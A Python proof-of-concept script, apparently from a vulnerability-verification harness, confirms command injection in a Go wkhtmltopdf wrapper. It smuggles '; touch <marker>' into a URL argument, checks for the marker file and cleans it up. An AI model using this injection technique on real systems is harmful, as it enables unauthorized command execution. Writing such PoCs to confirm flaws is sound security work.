#!/usr/bin/env python3
"""PoC: Command Injection in wkhtmltopdf Go Application — Demonstrates RCE via unsanitized URL input passed to shell command."""
import json
import subprocess, sys, time, os, signal

PROJECT_DIR = "./"
MARKER_FILE = "./pwned_marker_cmd_injection.txt"

def log(status: str, msg: str, **extra):
    """Emit a structured JSON log line. status: info|success|warning|error|confirmed|failed"""
    print(json.dumps({"status": status, "message": msg, **extra}))

def setup():
    """Install deps and prepare environment. For Go, just ensure module is ready."""
    # Clean up any previous marker file
    if os.path.exists(MARKER_FILE):
        os.remove(MARKER_FILE)
        log("info", "Removed previous marker file")
    
    # Download Go modules
    result = subprocess.run(
        ["go", "mod", "download"],
        cwd=PROJECT_DIR,
        capture_output=True,
        text=True
    )
    if result.returncode != 0:
        log("warning", f"go mod download had issues: {result.stderr}")
    else:
        log("info", "Go modules ready")

def exploit():
    """Execute the attack. Inject shell command to create a marker file."""
    # Payload: use semicolon to inject a command that creates a marker file
    # The vulnerable code does: exec.Command("sh", "-c", "wkhtmltopdf <url> output.pdf")
    # We inject: http://x; touch /tmp/pwned_marker_cmd_injection.txt
    payload = "http://example.com; touch " + MARKER_FILE
    
    log("info", f"Executing vulnerable Go app with payload: {payload}")
    
    result = subprocess.run(
        ["go", "run", "main.go", payload],
        cwd=PROJECT_DIR,
        capture_output=True,
        text=True,
        timeout=30
    )
    
    return {
        "returncode": result.returncode,
        "stdout": result.stdout,
        "stderr": result.stderr,
        "payload": payload,
        "marker_file": MARKER_FILE
    }

def validate(result) -> bool:
    """Check SPECIFIC evidence that proves the vulnerability exists.
    
    We look for the marker file created by the injected command.
    This is concrete evidence that command injection occurred."""
    marker_file = result.get("marker_file", MARKER_FILE)
    
    # Check if the marker file was created by our injected command
    if os.path.exists(marker_file):
        log("success", f"Marker file created: {marker_file}")
        
        # Verify it was actually created (get file info for additional evidence)
        try:
            stat_info = os.stat(marker_file)
            log("success", f"Marker file size: {stat_info.st_size} bytes, inode: {stat_info.st_ino}")
            return True
        except Exception as e:
            log("warning", f"Could not stat marker file: {e}")
            return True  # File exists, that's enough
    else:
        log("failed", "Marker file was not created - command injection may have failed")
        log("info", f"Application stderr: {result.get('stderr', 'N/A')}")
        return False

def cleanup():
    """Remove marker file created during exploitation."""
    try:
        if os.path.exists(MARKER_FILE):
            os.remove(MARKER_FILE)
            log("info", "Cleaned up marker file")
    except Exception as e:
        log("warning", f"Cleanup error: {e}")

if __name__ == "__main__":
    try:
        setup()
        result = exploit()
        confirmed = validate(result)
    except Exception as e:
        log("error", f"Execution failed: {e}")
        confirmed = False
    finally:
        cleanup()

    if confirmed:
        log("confirmed", "VULNERABILITY CONFIRMED")
        sys.exit(0)
    else:
        log("failed", "VULNERABILITY NOT CONFIRMED")
        sys.exit(1)
